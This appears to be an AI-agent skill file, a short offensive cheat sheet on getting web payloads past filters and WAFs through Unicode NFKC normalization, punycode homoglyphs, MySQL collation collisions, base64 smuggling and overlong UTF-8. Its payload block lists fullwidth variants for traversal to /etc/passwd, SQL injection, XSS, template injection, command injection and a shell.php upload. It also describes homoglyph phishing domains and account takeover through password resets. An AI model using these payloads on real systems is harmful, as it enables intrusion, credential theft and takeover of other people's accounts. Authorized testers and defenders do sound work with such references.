---
name: encoding-transformations
description: "Encoding/normalization bypass gadgets. Use when a filter/WAF blocks a payload but the app normalizes or decodes input afterward (Unicode NFKC, punycode, base64, overlong UTF-8)."
metadata:
  user-invocable: "true"
---

# Encoding and Transformations

## Shortcut
When a filter blocks your payload, hide it behind a transform the app applies *after* filtering. Fullwidth/compatibility Unicode chars that NFKC-normalize to ASCII slip `<`, `'`, `{{`, `/` past WAFs. Punycode/homoglyph domains and MySQL's loose collation enable account/email collisions. Base64 smuggles payloads into fields that decode them. Test by submitting the transformed form and checking the decoded result.

## Detection
- Submit a fullwidth variant (`＜img＞`) and see if it renders as `<img>` after normalization.
- For collisions: register `admin`-homoglyph and check if it maps to the real account on reset/login.
- False positives: if the app filters *after* normalization, the gadget won't help. Confirm the decoded/normalized value is what reaches the sink.

## Payloads
Unicode NFKC gadgets (payload -> after normalization):
```
‥/‥/‥/etc/passwd      (U+2025)   -> ../../../etc/passwd
＇ or ＇1＇=＇1         (U+FF07)   -> ' or '1'='1
＜img src=a onerror=x＞ (U+FF1C/1E) -> <img src=a onerror=x>
﹛﹛7*7﹜﹜             (U+FE5B)   -> {{7*7}}
＆＆whoami            (U+FF06)   -> &&whoami
shell.ｐʰｐ            (U+FF50..)  -> shell.php
```
Check what a target normalizes to:
```py
import unicodedata; [print(f, unicodedata.normalize(f, s)) for f in ("NFC","NFKC","NFKD")]
```
Punycode / MySQL collation collision:
```
раypal.com -> xn--ypal-43d9g.com      # homoglyph phishing / OAuth
SELECT 'admin' = 'admın';             # loose collation may return 1 -> reset ATO
```
Base64 smuggle: `echo -n "<payload>" | base64` into fields the backend base64-decodes.

## Bypasses
- Overlong UTF-8 (`%c0%ae` = `.`, `%c0%af` = `/`) for traversal/XSS past byte filters.
- Double/mixed encoding when one decode pass happens before the filter.

## Escalation & Impact
- Turns a "blocked" payload into a working XSS/SQLi/SSTI/traversal; impact is whatever the underlying bug delivers.
- Homoglyph/collation collisions -> 0-click account takeover via reset/OAuth linking.

## Tools
- CyberChef (Magic / NFKC), [unisub](https://github.com/tomnomnom/hacks/tree/master/unisub), jlajara Unicode WAF-bypass notes.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Encoding%20Transformations
- https://jlajara.gitlab.io/Bypass_WAF_Unicode
